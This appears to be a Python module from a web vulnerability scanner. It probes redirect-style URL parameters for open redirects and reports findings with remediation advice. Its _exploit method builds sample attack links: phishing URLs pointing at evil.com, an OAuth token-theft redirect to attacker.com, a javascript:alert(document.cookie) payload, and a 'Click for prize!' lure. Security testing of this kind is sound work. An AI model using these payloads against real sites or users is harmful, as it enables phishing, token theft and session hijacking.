from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
from .base import BaseScanner
from ..models import Vulnerability, Severity, VulnType, Form
from ..payloads import OPEN_REDIRECT

class RedirectScanner(BaseScanner):
    def scan(self, urls: list[str], forms: list[Form]) -> list[Vulnerability]:
        if not self.config.open_redirect:
            return []
        vulns = []
        for url in urls:
            vulns.extend(self._url(url))
        return vulns

    def _url(self, url: str) -> list[Vulnerability]:
        vulns = []
        parsed = urlparse(url)
        params = parse_qs(parsed.query, keep_blank_values=True)
        if not params:
            return vulns

        redirect_params = ['url', 'redirect', 'next', 'return', 'redir', 'dest', 
                          'destination', 'go', 'goto', 'link', 'returnUrl', 'return_url',
                          'checkout_url', 'continue', 'target', 'rurl', 'u']
        
        candidates = [p for p in params if any(r in p.lower() for r in redirect_params)]
        if not candidates:
            return vulns

        self.log(f"Redirect → {url[:60]}...")

        for param in candidates:
            for payload in OPEN_REDIRECT:
                r = self.get(self._inject(url, param, payload), allow_redirects=False)
                if r:
                    location = r.headers.get('Location', '')
                    if self._is_external(location, payload):
                        self.log(f"Open Redirect: {param}", "vuln")
                        vulns.append(Vulnerability(
                            vuln_type=VulnType.OPEN_REDIRECT,
                            severity=Severity.MEDIUM,
                            url=url,
                            param=param,
                            payload=payload,
                            evidence=f"Redirects to: {location}",
                            description=f"Open Redirect in '{param}'",
                            impact="Phishing attacks. OAuth token theft. Bypass security controls.",
                            remediation="Whitelist allowed redirect URLs. Use relative paths only.",
                            exploit=self._exploit(url, param),
                            cvss=4.7,
                            confidence=0.9,
                        ))
                        return vulns

        return vulns

    def _is_external(self, location: str, payload: str) -> bool:
        if not location:
            return False
        if 'evil.com' in location.lower():
            return True
        if payload in location:
            return True
        if location.startswith('//') or location.startswith('http://') or location.startswith('https://'):
            if 'evil' in location.lower() or not location.startswith(('http://localhost', 'https://localhost', '//')):
                return True
        return False

    def _inject(self, url: str, param: str, value: str) -> str:
        p = urlparse(url)
        params = parse_qs(p.query, keep_blank_values=True)
        params[param] = [value]
        return urlunparse((p.scheme, p.netloc, p.path, '', urlencode(params, doseq=True), ''))

    def _exploit(self, url: str, param: str) -> str:
        return f"""# PHISHING
{self._inject(url, param, "https://evil.com/phishing")}

# OAUTH TOKEN THEFT
# If used in OAuth flow, redirect to attacker-controlled callback:
{self._inject(url, param, "https://attacker.com/callback")}

# XSS VIA JAVASCRIPT PROTOCOL
{self._inject(url, param, "javascript:alert(document.cookie)")}

# SOCIAL ENGINEERING LINK
<a href="{self._inject(url, param, 'https://evil.com')}">Click for prize!</a>
"""
